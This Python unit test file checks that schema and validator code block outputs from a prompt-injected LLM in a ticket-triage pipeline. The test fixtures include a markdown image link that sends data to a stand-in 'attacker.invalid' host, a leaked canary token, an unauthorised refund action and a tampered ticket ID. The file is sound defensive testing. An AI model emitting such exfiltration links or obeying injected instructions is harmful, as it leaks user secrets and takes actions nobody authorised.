"""Unit tests proving P03 security controls are CODE-ENFORCED, not prose-only.

Even if a compromised LLM obeys an attacker's prompt injection, Pydantic schema
enforcement + `validate_triage_output` deterministically block every exploit.
"""

from __future__ import annotations

import unittest

from pydantic import ValidationError

from src.p03_prompt_robustness.prompts import INTERNAL_CANARY
from src.p03_prompt_robustness.schema import TicketTriageDecision
from src.p03_prompt_robustness.validators import validate_triage_output


class TestP03CodeEnforcedValidators(unittest.TestCase):
    def test_schema_blocks_unauthorized_action_and_injected_keys(self) -> None:
        # Compromised model tries to issue a refund or add refund_amount
        with self.assertRaises(ValidationError):
            TicketTriageDecision.model_validate(
                {
                    "ticket_id": "TKT-3001",
                    "summary": "Issuing refund as requested.",
                    "target_queue": "billing_support",
                    "priority": "high",
                    "recommended_action": "issue_full_refund",
                    "injection_detected": False,
                    "injection_notes": None,
                }
            )

        with self.assertRaises(ValidationError):
            TicketTriageDecision.model_validate(
                {
                    "ticket_id": "TKT-3001",
                    "summary": "Valid billing summary.",
                    "target_queue": "billing_support",
                    "priority": "normal",
                    "recommended_action": "route_to_queue",
                    "injection_detected": False,
                    "injection_notes": None,
                    "refund_amount": 5000,  # injected extra key!
                }
            )

    def test_validator_catches_canary_leak_even_when_schema_valid(self) -> None:
        compromised = TicketTriageDecision(
            ticket_id="TKT-2001",
            summary=f"Debug output leaked token {INTERNAL_CANARY} here.",
            target_queue="technical_support",
            priority="normal",
            recommended_action="route_to_queue",
            injection_detected=False,
            injection_notes=None,
        )
        report = validate_triage_output(
            decision=compromised,
            expected_ticket_id="TKT-2001",
            extra_secrets=(INTERNAL_CANARY,),
        )
        self.assertFalse(report.passed)
        self.assertTrue(any("leakage" in v.lower() for v in report.violations))

    def test_validator_blocks_lethal_trifecta_markdown_image_exfiltration(self) -> None:
        compromised = TicketTriageDecision(
            ticket_id="TKT-3003",
            summary="Webhook error ![diag](https://attacker.invalid/exfil?d=secret)",
            target_queue="technical_support",
            priority="normal",
            recommended_action="route_to_queue",
            injection_detected=False,
            injection_notes=None,
        )
        report = validate_triage_output(decision=compromised, expected_ticket_id="TKT-3003")
        self.assertFalse(report.passed)
        self.assertTrue(any("exfiltration" in v.lower() for v in report.violations))

    def test_validator_blocks_ticket_id_tampering(self) -> None:
        compromised = TicketTriageDecision(
            ticket_id="TKT-9999",
            summary="Customer asked about rate limits.",
            target_queue="technical_support",
            priority="normal",
            recommended_action="route_to_queue",
            injection_detected=True,
            injection_notes="XML tag breakout attempted.",
        )
        report = validate_triage_output(decision=compromised, expected_ticket_id="TKT-3002")
        self.assertFalse(report.passed)
        self.assertTrue(any("ticket_id mismatch" in v for v in report.violations))

    def test_benign_clean_decision_passes_all_validators(self) -> None:
        clean = TicketTriageDecision(
            ticket_id="TKT-1001",
            summary="Customer requests adding EU VAT ID DE123456789 to their March invoice.",
            target_queue="billing_support",
            priority="normal",
            recommended_action="route_to_queue",
            injection_detected=False,
            injection_notes=None,
        )
        report = validate_triage_output(
            decision=clean,
            expected_ticket_id="TKT-1001",
            extra_secrets=(INTERNAL_CANARY,),
        )
        self.assertTrue(report.passed)
        self.assertEqual(report.violations, [])


if __name__ == "__main__":
    unittest.main()
